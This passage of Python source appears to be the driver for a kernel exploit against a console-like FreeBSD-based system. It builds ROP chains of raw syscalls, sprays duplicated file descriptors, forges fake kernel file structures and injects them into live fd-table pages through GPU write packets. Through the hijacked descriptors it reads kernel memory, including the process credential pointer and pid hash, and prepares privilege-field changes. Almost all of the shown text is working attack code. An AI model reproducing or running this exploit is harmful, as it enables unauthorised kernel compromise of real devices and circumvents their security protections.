                         out=rep + 0x40)
            self.store_errno(r, rep + 0x50)
            # sysctlbyname("kern.ostype", ...) diagnostic
            self.call_lk(r, 0x121A0, a + F_LIMIT + 0xA0,
                         rep + 0x60, a + F_LIMIT + 0xC0, 0, 0,
                         out=rep + 0x58)
            self.store_errno(r, rep + 0x68)
            self.clear_r9(r)
            self.finish(r, stage_addr, next_addr, 0x78)
            return wrap(r.build(), stage_addr)
        rep = self.send_and_wait(self.cur_stage, build, payload, 0x78,
                                 timeout=15)
        if len(rep) != 0x78:
            print(f'    limits: report missing ({len(rep)}B): {rep.hex()}')
            return None
        v = struct.unpack('<15Q', rep)
        ret_g = s64(v[0]); cur = v[1]; maxl = v[2]
        ret_raw = s64(v[3]); raw_val = u32(rep, 0x20)
        raw_errno = u32(rep, 0x28); recv_ret = s64(v[6])
        raw_len = v[7]
        ret_bn1 = s64(v[8]); val_bn1 = u32(rep, 0x48); err_bn1 = u32(rep, 0x50)
        ret_bn2 = s64(v[11]); val_bn2 = u32(rep, 0x60); err_bn2 = u32(rep, 0x68)
        def _obj_code(x):
            return {2:'ENOENT',14:'EFAULT',22:'EINVAL',1:'EPERM',12:'ENOMEM',13:'EACCES'}.get(x, str(x))
        print(f'    limits: getrlimit ret={ret_g} cur={cur} max={maxl}')
        print(f'    limits: sysctl(202,{{1,27}}) ret={ret_raw} val={raw_val} '
              f'errno={raw_errno}({_obj_code(raw_errno)}) oldlenp={raw_len} '
              f'recv={recv_ret}')
        print(f'    limits: sysctlbyname(maxfilesperproc) ret={ret_bn1} '
              f'val={val_bn1} errno={err_bn1}({_obj_code(err_bn1)})')
        print(f'    limits: sysctlbyname(kern.ostype) ret={ret_bn2} '
              f'val={val_bn2} errno={err_bn2}({_obj_code(err_bn2)})')
        maxfiles = 0; method = None
        if ret_raw == 0 and raw_val > 0:
            maxfiles = raw_val; method = 'raw'
        elif ret_bn1 == 0 and val_bn1 > 0:
            maxfiles = val_bn1; method = 'byname'
        if ret_g != 0 or maxfiles == 0:
            return None
        return {'cur': cur, 'max': maxl, 'maxfiles': maxfiles,
                'method': method}

    def set_fd_limits(self, cur, maxl, maxfiles):
        a = self.arena
        payload = self._limit_payload(cur, maxl, maxfiles)
        def build(stage_addr, next_addr):
            r = self.new_rop(stage_addr)
            rep = self.rep_addr(stage_addr)
            self.recv_into(r, a + F_LIMIT, len(payload), out=rep + 0x00)
            # setrlimit(RLIMIT_NOFILE=8, &rlim at a+F_LIMIT+0x90)
            self.sc(r, 195, 8, a + F_LIMIT + 0x90, out=rep + 0x08)
            # Ensure r9=0, then put 4 in r10 via a harmless getpid syscall
            # (stub moves rcx->r10), and r9 |= r10 so sysctl arg6 newlen=4.
            self.clear_r9(r)
            self.sc(r, 20, 0, 0, 0, a4=4)
            r.align(); r.qw(self.LC + LC_OR_R9_R10)
            # raw sysctl(202, MIB, 2, oldp=scratch, oldlenp, newp=&newval, 4)
            self.sc(r, 202, a + F_LIMIT, 2,
                    a + F_LIMIT + 0xE0, a + F_LIMIT + 0x20,
                    a + F_LIMIT + 0x80, out=rep + 0x10)
            self.store_errno(r, rep + 0x18)
            # Clear r9 before later mmap/write syscall arg6 offset is used.
            self.clear_r9(r)
            self.finish(r, stage_addr, next_addr, 0x20)
            return wrap(r.build(), stage_addr)
        rep = self.send_and_wait(self.cur_stage, build, payload, 0x20,
                                 timeout=15)
        if len(rep) != 0x20:
            print(f'    limits: set report missing ({len(rep)}B): {rep.hex()}')
            return False
        v = struct.unpack('<4Q', rep)
        err = u32(rep, 0x18)
        print(f'    limits: setrlimit({cur},{maxl}) ret={s64(v[1])} '
              f'sysctl(maxfilesperproc={maxfiles}) ret={s64(v[2])} '
              f'errno={err} recv={s64(v[0])}')
        return s64(v[1]) == 0 and s64(v[2]) == 0

    def ensure_fd_limit(self, required):
        lim = self.get_fd_limits()
        if lim is None:
            print('    limits: unable to read limits; attempting dup retries anyway')
            return None
        eff = min(lim['cur'], lim['maxfiles'])
        print(f'    limits: effective maxfd={eff} (need >={required})')
        if eff >= required:
            return lim
        raise_to = max(required + 16, 40000)
        new_cur = max(lim['cur'], raise_to)
        new_max = M64 if lim['max'] == M64 else max(lim['max'], new_cur)
        new_mf = max(lim['maxfiles'], raise_to)
        print(f'    limits: raising RLIMIT_NOFILE {lim["cur"]}/{lim["max"]} -> '
              f'{new_cur}/{new_max}, maxfilesperproc {lim["maxfiles"]} -> {new_mf}')
        self.set_fd_limits(new_cur, new_max, new_mf)
        lim2 = self.get_fd_limits()
        if lim2:
            eff2 = min(lim2['cur'], lim2['maxfiles'])
            print(f'    limits: effective maxfd now={eff2}')
        return lim2 or lim

    def dup_until(self, threshold, label='retry'):
        q = self.q
        last = q['lastDup']
        chunk = 680
        while last < threshold:
            def build(stage_addr, next_addr):
                r = self.new_rop(stage_addr)
                rep = self.rep_addr(stage_addr)
                self.emit_dup_raw(r, self.q['zeroFd'], chunk, out_last=rep)
                self.finish(r, stage_addr, next_addr, 8)
                return wrap(r.build(), stage_addr)
            rep = self.send_and_wait(self.cur_stage, build, b'', 8, timeout=20)
            if len(rep) != 8:
                print(f'    {label}: dup report missing ({len(rep)}B): {rep.hex()}')
                return False
            last = s64(struct.unpack('<Q', rep)[0])
            if last < 0:
                print(f'    {label}: dup failed (EMFILE? last={last})')
                return False
            q['lastDup'] = last
            q['expectedDups'] = last - q['firstDup'] + 1
            print(f'    {label}: dups+{chunk} last={last} (target>={threshold})')
        return True

    def run_tail_retries(self):
        """Disabled (R11an): vfork child inherits /dev/gc fd but it does not
        map to the child pid's GC context (enter_gc_driver(pid,3)); GPU submit
        returns EPERM errno=1 (moto-18: subA/subB=-1, subB_errno=1).  Fail
        fast and relaunch instead of wasting attempts/state in a child."""
        print('    vfork disabled: child GC context mismatch (EPERM) -> '
              'relaunch required')
        return False

    # ── setup / apply_tail / injection / probe ───────────────────────
    def setup_exploit(self, c1, c2, tail_chunks, expected_dups,
                      tail_override=None, chunks_override=None):
        q = self.q
        first_dup = q['firstDup']; last_dup = q['lastDup']
        cand = []
        for scan, region in ((c2, 'c2'), (c1, 'c1')):
            for t in scan['tails']:
                pg = t['pg']
                page = scan['b'][pg * P756_SZ:(pg + 1) * P756_SZ]
                desc = (f"{region}:p{pg}:0x{t['val']}:z{t['zero']}:"
                        f"t16=0x{t['tail16']}{':S' if t['strong'] else ':w'}")
                cand.append({'region': region, 'pg': pg,
                             'val': t['val'], 'big': t['big'],
                             'zero': t['zero'], 'o0': t['o0'],
                             'tail16': t['tail16'], 'strong': t['strong'],
                             'chunks': q.get('tailChunksByBig', {}).get(
                                 t['val'], tail_chunks),
                             'page': page, 'desc': desc})
        # sort strong desc, zero desc, c2 first, pg asc
        def cand_key(c):
            return (0 if c['strong'] else 1,
                    -c['zero'],
                    0 if c['region'] == 'c2' else 1,
                    c['pg'])
        cand.sort(key=cand_key)
        if tail_override is not None:
            # R11bi: keep other strong tails at this boundary as fallbacks
            # (e.g. 11bg had 2 strong tails; first k24 was invalid).
            strict = [tail_override]
            for c in cand:
                if (c['strong'] and
                        (c['region'], c['pg']) !=
                        (tail_override['region'], tail_override['pg'])):
                    strict.append(c)
        else:
            strict = [c for c in cand if c['strong']]
        q['tails'] = strict
        q['leakCand'] = [c['desc'] for c in cand]
        q['leak'] = strict[0]['desc'] if strict else 'none'
        q['wantFake'] = fgetfl_expected(FAKE_FLAGS)
        q['slotWant'] = [fgetfl_expected((FAKE_FLAGS & ~0xFF00) | ((i & 0xFF) << 8))
                         for i in range(RUNLEN)]
        PAY0 = 0x20007FFFFFFFFFF
        PAY1 = 0x4000000001FFFFF
        base_path = 0
        targets = []
        # Skip the WebContent-style base-table target: in libSceNet the
        # firstDup row index differs from WebContent and background threads
        # can interleave fds.  Scanned targets from cap16k/cap8k pages give
        # plenty of valid zeroFd rows (previous successful hit was fd 342).
        scanned = (p756_scan_targets(c2, 'c2', first_dup, last_dup) +
                   p756_scan_targets(c1, 'c1', first_dup, last_dup))
        for tc in scanned:
            if any(h['region'] == tc['region'] and h['pg'] == tc['pg']
                   for h in targets):
                continue
            # R11az: keep fdtable-like pages with up to 8 outlier rows
            # (live pages have 1-2 special fds: 340/341, 339/340).  Drop mix
            # k0 pages (~80 unique low-fd rows) and stale pages already
            # injected at a previous boundary (44 rows -> total-count=44).
            if tc['count'] < 150 or (tc['total'] - tc['count']) > 8:
                continue
            targets.append(tc)
        fresh_set = q.get('freshPages', set())
        live_set = q.get('liveFps', set())
        live_mode = bool(q.get('liveMode'))
        for t in targets:
            t['fresh'] = (t['region'], t['pg']) in fresh_set
            t['live'] = live_mode and (t['fp'] in live_set)
        # PASO5: live-by-construction (new fp not in previous dumps) first;
        # when liveMode is active drop old-fp targets (retired or unproven).
        # R11bn fresh stays only as fallback for non-liveMode (first level).
        live_targets = [t for t in targets if t.get('live')]
        if live_mode:
            targets = live_targets
        targets.sort(key=lambda t: (0 if t.get('base') else 1,
                                    0 if t.get('live') else 1,
                                    0 if t.get('fresh') else 1, -t['count']))
        q['targets'] = targets[:P756_MAX_TARGETS]
        cand_set = set()
        for tg in q['targets']:
            cand_set.update(tg['cands'])
        cand_sorted = sorted(cand_set)
        if len(cand_sorted) > P756_MAX_CAND_FDS:
            cand_sorted = cand_sorted[:P756_MAX_CAND_FDS]
        q['candFds'] = cand_sorted
        q['injOk'] = 0; q['injN'] = 0; q['basePath'] = base_path
        tb = q['targets'][0] if q['targets'] else None
        nfresh = sum(1 for t in q['targets'] if t.get('fresh'))
        nlive = sum(1 for t in q['targets'] if t.get('live'))
        print(f'    setup: cand={len(cand)} strict={len(strict)} '
              f'targets={len(q["targets"])} live={nlive} '
              f'fresh={nfresh} liveMode={live_mode} '
              f'candFds={len(q["candFds"])} basePath={base_path}')
        for t in q['targets'][:10]:
            print(f'      tgt {t["region"]}:p{t["pg"]} s=0x{t["s"]:x} '
                  f'cnt={t["count"]} live={t.get("live", False)} '
                  f'fresh={t.get("fresh", False)} '
                  f'base={t.get("base", False)} cands={t["cands"][:6]}')
        if strict and tb:
            tc = (chunks_override if chunks_override is not None
                  else strict[0].get('chunks', tail_chunks))
            self.apply_tail(0, tc)
            print(f'    apply_tail: ready={q.get("exploitReady")} '
                  f'p24={q.get("p24pg")} fromC2={q.get("p24FromC2")} '
                  f'tb={tb["region"]}:p{tb["pg"]} s=0x{tb["s"]:x} '
                  f'basePath={q.get("basePath")} kBase=0x{q.get("kBase",0):x} '
                  f'k24=0x{q.get("k24",0):x} fakeK=0x{q.get("fakeK",0):x} '
                  f'realFp=0x{q.get("origFp",0):x} fops=0x{q.get("fops",0):x} '
                  f'slide=0x{q.get("slide",0):x} readSafe={q.get("readSafe")} '
                  f'twentyTwo={q.get("twentyTwo")}')
            # print fake fd slotWant and kfake values for debug
            print(f'      wantFake=0x{q["wantFake"]:x} '
                  f'slotWant[0..3]={[hex(x) for x in q["slotWant"][:4]]}')
        else:
            q['exploitReady'] = False
            print('    setup: no strict tail or target -> not ready')
        return q.get('exploitReady', False)

    def apply_tail(self, idx, tail_chunks):
        q = self.q
        tail = q['tails'][idx]
        tail_chunks = tail.get('chunks', tail_chunks)
        targets = q['targets']
        tbBase = next((t for t in targets if t.get('base')), None)
        tb = tbBase or next((t for t in targets if not t.get('base')), None) or targets[0]
        q['basePath'] = 1 if tbBase else 0
        q['tailIdx'] = idx; q['tailChunks'] = tail_chunks
        q['p24FromC2'] = tail['region'] == 'c2'
        p24pg = tail['pg']
        q['p24pg'] = p24pg; q['tbBpg'] = tb['pg']; q['tbOff'] = tb['s']
        q['tbFp'] = tb['fp']; q['tbCount'] = tb['count']
        q['tbFromC2'] = tb['region'] == 'c2'
        kBase = tail['big']
        k24 = (kBase + tail_chunks * 0x4000) & M64
        realFp = tb['fp'] & M64
        slide = q['slide'] & M64
        def add(base, off):
            return (base + off) & M64
        kfakeA = add(k24, FAKE_OFF); kfakeB = add(k24, FAKE_OFF2)
        kfakeC = add(k24, FAKE_OFF3); kfakeD = add(k24, FAKE_OFF4)
        kfakeE = add(k24, FAKE_OFF5); kfakeF = add(k24, FAKE_OFF6)
        kfakeG = add(k24, FAKE_OFF7); kfakeH = add(k24, FAKE_OFF8)
        kfakeI = add(k24, FAKE_OFF9); kfakeJ = add(k24, FAKE_OFF10)
        kfakeK = add(k24, FAKE_OFF11); kfakeL = add(k24, FAKE_OFF12)
        kfakeM = add(k24, FAKE_OFF13); kfakeN = add(k24, FAKE_OFF14)
        kfakeO = add(k24, FAKE_OFF15); kfakeP = add(k24, FAKE_OFF16)
        kfakeQ = add(k24, FAKE_OFF17); kfakeR = add(k24, FAKE_OFF18)
        kfakeS = add(k24, FAKE_OFF19); kfakeT = add(k24, FAKE_OFF20)
        kfakeU = add(k24, FAKE_OFF21); kfakeV = add(k24, FAKE_OFF22)
        fakeOpsKVA = add(k24, FAKE_OPS)
        q['fakeOps'] = fakeOpsKVA
        wrTarget = add(k24, WRITE_OFF)
        fdataA = (wrTarget - 0x1C) & M64
        fdataB = ((realFp + 0x10) - 0xBC) & M64
        fdataC = ((realFp + 0x14) - 0xBC) & M64
        fdataD = (wrTarget - 0xBC) & M64
        fdataE = (wrTarget - 0xBC) & M64
        fdataF = (wrTarget - 0xBC) & M64
        fdataG = (wrTarget - 0xBC) & M64
        wr32 = add(k24, WRITE32_OFF)
        fdataH = (realFp + 0x10) & M64
        fdataI = ((realFp + 0x24) - 0xBC) & M64
        fdataJ = ((realFp + 0x28) - 0xBC) & M64
        fdataK = (wrTarget - 0xBC) & M64
        fdataL = (wrTarget - 0xBC) & M64
        fdataM = (wrTarget - 0xBC) & M64
        fdataN = (wrTarget - 0xBC) & M64
        fdataO = (wrTarget - 0xBC) & M64
        fdataP = (wrTarget - 0xBC) & M64
        fdataQ = (wrTarget - 0xBC) & M64
        foChmodAddr = (P756_SHMOPS + slide + 0x40) & M64
        scratchAddr = add(k24, SCRATCH_OFF)
        fdataR = (foChmodAddr - 0x14) & M64
        fdataS = (foChmodAddr - 0xBC) & M64
        fdataT = ((foChmodAddr + 4) - 0xBC) & M64
        fdataU = (scratchAddr - 4) & M64
        fdataV = (scratchAddr - 0xBC) & M64
        q['newFoLow'] = (0x804753E8 + slide) & 0xFFFFFFFF
        q['wr32'] = wr32
        fops = (P756_SHMOPS + slide) & M64
        q['fakeK'] = kfakeA; q['fakeK2'] = kfakeB
        q['wrTarget'] = wrTarget; q['origFp'] = realFp; q['fops'] = fops
        q['expWrite'] = 0x1AB & 0x1FF
        q['kBase'] = kBase; q['k24'] = k24
        q['expRead'] = kBase & 0xFFFFFFFF
        q['readSafe'] = (slide > 0 and q.get('slideCount', 0) >= 2)
        q['twentyTwo'] = ((tb['s'] + 43 * 0x30 + 8) <= P756_SZ)
        DBG_S = (0xFFFFFFFF81C94064 + slide) & M64
        q['dbgS'] = DBG_S
        q['testVA'] = P756_SRC + 0x3F00
        MASK_ADDR = (0xFFFFFFFF837C9E30 + slide) & M64
        HASH_ADDR = (0xFFFFFFFF837C9E38 + slide) & M64
        DMAP1_ADDR = (0xFFFFFFFF83D89294 + slide) & M64
        DMAP2_ADDR = (0xFFFFFFFF83D89298 + slide) & M64
        STATIC_RDS = [MASK_ADDR, MASK_ADDR + 4, HASH_ADDR, HASH_ADDR + 4,
                      DMAP1_ADDR, DMAP2_ADDR, DBG_S, DBG_S + 4, DBG_S + 8,
                      DBG_S + 0xC, DBG_S + 0x24, DBG_S + 0x28,
                      DBG_S + 0x88, DBG_S + 0x8C]
        extFds = [((a - 0xBC) & M64) for a in STATIC_RDS] + [0] * 8
        offs = FAKE_OFF_SLOTS + EXT_OFFS
        fdsA = [fdataA, fdataB, fdataC, fdataD, fdataE, fdataF, fdataG,
                fdataH, fdataI, fdataJ, fdataK, fdataL, fdataM, fdataN,
                fdataO, fdataP, fdataQ, fdataR, fdataS, fdataT, fdataU,
                fdataV] + extFds
        q['slotOffs'] = offs
        page24 = bytearray(P756_SZ)
        for i in range(len(offs)):
            off = offs[i]
            put_u64(page24, off + 0x00, fdsA[i])
            put_u64(page24, off + 0x08, fops)
            put_u32(page24, off + 0x20, 0)
            put_u32(page24, off + 0x24,
                    (FAKE_FLAGS & ~0xFF00) | ((i & 0xFF) << 8))
            put_u32(page24, off + 0x28, FAKE_REFCOUNT)
        put_u64(page24, FAKE_OFF16 + 0x08, fakeOpsKVA)
        put_u64(page24, FAKE_OPS + 0x40, (0xFFFFFFFF804753E8 + slide) & M64)
        put_u32(page24, WRITE_OFF - 8, 1)
        put_u32(page24, WRITE_OFF - 4, 1)
        put_u32(page24, WRITE_OFF, 0)
        put_u32(page24, SCRATCH_OFF, 0)
        put_u32(page24, SCRATCH_OFF + 4, 0)
        put_u32(page24, SCRATCH_OFF + 0x18, 0)
        self.page24 = page24
        kfakes = [kfakeA, kfakeB, kfakeC, kfakeD, kfakeE, kfakeF, kfakeG,
                  kfakeH, kfakeI, kfakeJ, kfakeK, kfakeL, kfakeM, kfakeN,
                  kfakeO, kfakeP, kfakeQ, kfakeR, kfakeS, kfakeT, kfakeU,
                  kfakeV] + [add(k24, o) for o in EXT_OFFS]
        q['kfakeVals'] = kfakes
        p24Addr = ((P756_P2 if q['p24FromC2'] else P756_P) +
                   p24pg * P756_SZ)
        q['p24Addr'] = p24Addr
        q['exploitReady'] = True
        # R11bm: tail page is a buddy/free page with kernel freelist
        # pointers at offsets 8/16 (pz2046: q0=0, q1=kptr, q2=kptr).
        # Never overwrite page offsets 0x00..0x1F: preserve the freelist
        # links so allocator traversal cannot crash.  Slots live in
        # 0x0020..0x2F2C; write from +0x20, size 0x2FE0.
        q['pm4W24'] = make_pm4_write(P756_SRC + 0x20, p24Addr + 0x20,
                                     size=0x2FE0)
        q['pm4R'] = make_pm4_read(p24Addr, P756_DST + P756_VPLEN + p24pg * P756_SZ)
        q['note'] = (f'tailTry={idx+1}/{len(q["tails"])}|chunks={tail_chunks}|'
                     f'kBase=0x{kBase:x}|'
                     f'k24=0x{k24:x}|realFp=0x{realFp:x}|fops=0x{fops:x}|'
                     f'slide=0x{slide:x}|readSafe={q["readSafe"]}|'
                     f'twentyTwo={q["twentyTwo"]}|base={q["basePath"]}')

    def _fcntl_probe(self, early=False):
        q = self.q
        cands = q['candFds']
        n = len(cands)
        def build_probe(stage_addr, next_addr):
            r = self.new_rop(stage_addr)
            rep = self.rep_addr(stage_addr)
            for i, fd in enumerate(cands):
                self.sc(r, 92, fd, 3, 0, out=rep + i * 8)
            self.finish(r, stage_addr, next_addr, n * 8)
            return wrap(r.build(), stage_addr)
        rep = self.send_and_wait(self.cur_stage, build_probe, b'', n * 8,
                                 timeout=15)
        if len(rep) != n * 8:
            print(f'    probe report missing ({len(rep)}B)')
            return None
        vals = struct.unpack(f'<{n}Q', rep)
        want = q['slotWant']
        hit = -1; hitSlot = -1; hitVal = None
        shown = []
        for i, fd in enumerate(cands):
            val = vals[i] & 0xFFFFFFFF
            if len(shown) < 8:
                shown.append(f'{fd}:0x{val:x}')
            if hit < 0 and val in want:
                si = want.index(val)
                h = fd - si
                if (h >= 0 and h + (RUNLEN - 1) <= q['lastDup'] and
                        h + (RUNLEN - 1) >= q['firstDup']):
                    hitSlot = si; hit = h; hitVal = val
        q['lastProbeRaw'] = [vals[i] & 0xFFFFFFFF for i in range(n)]
        if early:
            if hit >= 0:
                print(f'    early probe: hit={hit} slot={hitSlot} '
                      f'hitVal={hex(hitVal)} vals[0..7]={shown}')
            return {'hit': hit, 'slot': hitSlot, 'val': hitVal, 'shown': shown}
        print(f'    probe: vals[0..7]={shown} hit={hit} slot={hitSlot} '
              f'hitVal={hex(hitVal) if hitVal is not None else None}')
        q['hitFd'] = hit; q['hitSlot'] = hitSlot
        if hit < 0:
            return None
        return {'hit': hit, 'slot': hitSlot, 'val': hitVal}

    def _read_target_page(self, region, pg):
        """R11ao: re-read one 16KB donor page via GPU right before injection."""
        q = self.q; a = self.arena
        base = (P756_P2 if region == 'c2' else P756_P) + pg * P756_SZ
        pm4 = make_pm4_read(base, P756_DST, pages=1)
        def build(stage_addr, next_addr):
            r = self.new_rop(stage_addr)
            rep = self.rep_addr(stage_addr)
            self.recv_into(r, P756_CMD, len(pm4), out=rep + 0x00)
            self.sc(r, 54, q['gcFd'], P756_GC_SUBMIT,
                    a + F_SUBWRITE, out=rep + 0x08)
            self.sc(r, 240, a + F_SLEEP50, 0, out=rep + 0x10)
            self.finish(r, stage_addr, next_addr, 0x18,
                        extra=[(P756_DST, P756_SZ)])
            return wrap(r.build(), stage_addr)
        rep = self.send_and_wait(self.cur_stage, build, pm4, 0x18, timeout=10)
        if len(rep) != 0x18:
            print(f'    page verify {region}:p{pg}: report missing ({len(rep)}B)')
            return None
        v = struct.unpack('<3Q', rep)
        if s64(v[1]) != 0 or s64(v[2]) != 0:
            print(f'    page verify {region}:p{pg}: syscall failure '
                  f'{list(map(hex, v))}')
            return None
        data = self.recv_n(P756_SZ, 5)
        if len(data) != P756_SZ:
            print(f'    page verify {region}:p{pg}: short read {len(data)}B')
            return None
        return data

    def run_inject_probe(self):
        q = self.q
        a = self.arena
        targets = q['targets']
        kf = q['kfakeVals']
        q['injN'] = len(targets); q['injOk'] = 0
        injected = []
        hit_tgt = None
        first_flag = True
        for ti, tgt in enumerate(targets):
            region = tgt['region']; pg = tgt['pg']; s = tgt['s']
            off_dst = (0 if region == 'c2' else P756_VPLEN) + pg * P756_SZ
            snap = bytes(self.dst[off_dst:off_dst + P756_SZ])
            live = bool(tgt.get('live'))
            if live:
                # PASO5: fp not present in previous dumps (new source dup2
                # after old table retired) => page is live by construction.
                # Do NOT issue the GPU page-verify read; use the dump snapshot.
                cur = snap
            else:
                # Fallback (first level 2048 has no previous dump): R11ao
                # verify the donor page still holds the dumped fd-table bytes.
                cur = self._read_target_page(region, pg)
                if cur is None:
                    print(f'    inj {ti} {region}:p{pg}: page verify read failed')
                    return False
                if cur != snap:
                    # R11bh: a live fdtable page may have changed entries since
                    # the dump (background fd open/close).  Allow injecting the
                    # updated page if it still holds enough rows with origFp;
                    # otherwise it was reused by unrelated memory -> skip.
                    orig_fp = q.get('origFp', 0)
                    crows = 0
                    off = s
                    while off + 0x30 <= P756_SZ:
                        if u64(cur, off) == orig_fp:
                            crows += 1
                        off += 0x30
                    need = max(64, (tgt.get('count', 0) * 3) // 5)
                    if crows >= need:
                        print(f'    inj {ti} {region}:p{pg}: page changed but '
                              f'still fdtable (rows={crows}/{tgt.get("count", 0)}) '
                              f'-> inject updated')
                    else:
                        print(f'    inj {ti} {region}:p{pg}: page changed since '
                              f'dump (reused) -> skip (rows={crows})')
                        continue
            # R11br: save the exact pre-injection page (R11bh may have
            # injected an updated cur != dump snap) for exact restore.
            tgt['_snap'] = bytes(cur)
            pb = bytearray(cur)
            nfit = min(len(kf), max(0, (P756_SZ - s) // 0x30))
            orig_fp = q.get('origFp', 0)
            nwrote = 0
            for i in range(nfit):
                ro_ = s + i * 0x30
                if u64(pb, ro_) == orig_fp:
                    put_u64(pb, ro_, kf[i])
                    nwrote += 1
            first = first_flag
            first_flag = False
            if first:
                print(f'    inj0: page {region}:p{pg} s=0x{s:x} '
                      f'live={live} rows_written={nwrote}/{nfit} '
                      f'origFp=0x{orig_fp:x}')
            dst_base = (P756_P2 if region == 'c2' else P756_P) + pg * P756_SZ
            descWB = make_pm4_write(P756_SRC, dst_base)
            if first:
                payload = bytes(self.page24) + q['pm4W24'] + bytes(pb) + descWB
            else:
                payload = bytes(pb) + descWB

            def build_inj(stage_addr, next_addr, first=first):
                r = self.new_rop(stage_addr)
                rep = self.rep_addr(stage_addr)
                ro = 0
                if first:
                    self.recv_into(r, P756_SRC, P756_SZ, out=rep + ro); ro += 8
                    self.recv_into(r, P756_CMD, 0x1c, out=rep + ro); ro += 8
                    self.sc(r, 54, q['gcFd'], P756_GC_SUBMIT,
                            a + F_SUBWRITE, out=rep + ro); ro += 8
                    self.sc(r, 240, a + F_SLEEP50, 0, out=rep + ro); ro += 8
                self.recv_into(r, P756_SRC, P756_SZ, out=rep + ro); ro += 8
                self.recv_into(r, P756_CMD, 0x1c, out=rep + ro); ro += 8
                self.sc(r, 54, q['gcFd'], P756_GC_SUBMIT,
                        a + F_SUBWRITE, out=rep + ro); ro += 8
                self.sc(r, 240, a + F_SLEEP50, 0, out=rep + ro); ro += 8
                self.finish(r, stage_addr, next_addr, ro)
                return wrap(r.build(), stage_addr)

            rep = self.send_and_wait(self.cur_stage, build_inj, payload,
                                     0x40 if first else 0x20, timeout=15)
            if len(rep) != (0x40 if first else 0x20):
                print(f'    inj {ti}: report missing ({len(rep)}B)')
                return False
            v = struct.unpack('<8Q' if first else '<4Q', rep)
            ok = all(s64(x) == 0 for x in v[2::4]) and all(s64(x) == 0 for x in v[3::4])
            if not ok:
                print(f'    inj {ti} {region}:p{pg} bad results {list(map(hex,v))}')
                return False
            q['injOk'] += 1
            injected.append(tgt)
            if len(injected) <= 3 or len(injected) == len(targets):
                print(f'    inj {len(injected)}/{len(targets)} {region}:p{pg} ok')
            # Probe after every page: active table pages return the fake
            # F_GETFL marker immediately, so stop injecting remaining
            # (possibly retired) pages and avoid unnecessary kernel writes.
            pr = self._fcntl_probe(early=True)
            if pr is None:
                return False
            if pr['hit'] >= 0:
                q['hitFd'] = pr['hit']; q['hitSlot'] = pr['slot']
                hit_tgt = tgt
                print(f'    early hit after inj {len(injected)}/{len(targets)} '
                      f'{region}:p{pg}; stopping further injections')
                break
        # R11aw: only the target where the early hit landed is a live fdtable
        # page; earlier injected targets were stale and must NOT be written
        # back at the final restore (their frames may have been reused).
        # R11br: restore those stale injected targets IMMEDIATELY now (before
        # post phases), reverting our 44 kfake rows while the frames are still
        # ours; moto-76 left 4 stale pages injected for ~1.7s and died in the
        # first post-phase body after remap_read (vmid read 0B/4.55s).
        stale_inj = [t for t in injected if t is not hit_tgt]
        if hit_tgt is not None and stale_inj:
            if not self._restore_all_targets(q, 'stale-inj',
                                             targets=stale_inj, do_ids=False):
                print('    stale restore failed')
                return False
        q['targets'] = [hit_tgt] if hit_tgt is not None else injected
        q['injN'] = len(injected)
        print(f'    injection complete: {q["injOk"]}/{q["injN"]} targets injected; '
              f'hit={q.get("hitFd", -1)}')
        return True

    def run_probe_and_read(self):
        q = self.q
        a = self.arena
        pr = self._fcntl_probe(early=False)
        if pr is None:
            return False
        hit = pr['hit']; hitSlot = pr['slot']
        if not (q.get('readSafe') and q.get('twentyTwo')):
            print('    probe: hit but readSafe/twentyTwo false')
            return False
        # credR
        out1 = a + F_OUT + 0x00; out2 = a + F_OUT + 0x10
        def build_cred(stage_addr, next_addr):
            r = self.new_rop(stage_addr)
            rep = self.rep_addr(stage_addr)
            self.sc(r, 54, hit + 1, 0x4004A101, out1, out=rep + 0x00)
            self.sc(r, 54, hit + 2, 0x4004A101, out2, out=rep + 0x08)
            self.sc(r, 92, hit, 3, 0, out=rep + 0x10)
            self.finish(r, stage_addr, next_addr, 0x18,
                        extra=[(a + F_OUT, 0x20)])
            return wrap(r.build(), stage_addr)
        rep = self.send_and_wait(self.cur_stage, build_cred, b'', 0x18, timeout=15)
        blob = self.recv_n(0x20, 5) if len(rep) == 0x18 else b''
        if len(rep) != 0x18 or len(blob) != 0x20:
            print(f'    credR report/blob missing ({len(rep)}B/{len(blob)}B)')
            return False
        cr = struct.unpack('<3Q', rep)
        lo = struct.unpack_from('<I', blob, 0x00)[0]
        hi = struct.unpack_from('<I', blob, 0x10)[0]
        cred = lo | (hi << 32)
        cred_ok = (lo != 0xFFFFFFFF and hi != 0xFFFFFFFF and
                   0xFFFF800000000000 <= cred < 0xFFFFFFFFFFFFFFFF)
        q['cred'] = cred; q['credOk'] = cred_ok
        print(f'    credR: ioctl1={s64(cr[0])} ioctl2={s64(cr[1])} '
              f'getfl={hex(cr[2] & 0xffffffff)} lo=0x{lo:x} hi=0x{hi:x} '
              f'cred=0x{cred:x} credOk={cred_ok}')
        if not cred_ok:
            return False
        if hit + 43 > q['lastDup']:
            print('    staticR: hitFd+43 > lastDup')
            return False
        def build_static(stage_addr, next_addr):
            r = self.new_rop(stage_addr)
            rep = self.rep_addr(stage_addr)
            for i in range(14):
                self.sc(r, 54, hit + 22 + i, 0x4004A101,
                        a + F_DROUT + i * 4, out=rep + i * 8)
            self.finish(r, stage_addr, next_addr, 14 * 8,
                        extra=[(a + F_DROUT, 56)])
            return wrap(r.build(), stage_addr)
        rep = self.send_and_wait(self.cur_stage, build_static, b'', 14 * 8,
                                 timeout=15)
        blob = self.recv_n(56, 5) if len(rep) == 14 * 8 else b''
        if len(rep) != 14 * 8 or len(blob) != 56:
            print(f'    staticR report/blob missing ({len(rep)}B/{len(blob)}B)')
            return False
        vals = struct.unpack('<14Q', rep)
        rets_ok = all(s64(v) == 0 for v in vals)
        pre = [u32(blob, i * 4) for i in range(14)]
        mk64 = lambda lo_, hi_: (lo_ | (hi_ << 32)) if lo_ >= 0 and hi_ >= 0 else 0
        mask = mk64(pre[0], pre[1])
        phash = mk64(pre[2], pre[3])
        d1 = pre[4]; d2 = pre[5]
        dmap_base = (0xFFFF800000000000 | (d1 << 39) | (d2 << 30)) & M64
        preSf = mk64(pre[6], pre[7]); preT = mk64(pre[8], pre[9])
        preQa = mk64(pre[10], pre[11]); preUt = mk64(pre[12], pre[13])
        newSf = (preSf | 0x14) & M64
        newT = ((preT & ~0xFF00) | 0x8200) & M64
        newQa = (preQa | (0x103 << 8)) & M64
        newUt = (preUt | (1 << 32)) & M64
        pid32 = q['pid'] & 0xFFFFFFFF
        bucket = (phash + ((pid32 & mask) * 8)) & M64
        q['pidMask'] = mask; q['pidHash'] = phash
        q['dmap1'] = d1; q['dmap2'] = d2; q['dmapBase'] = dmap_base
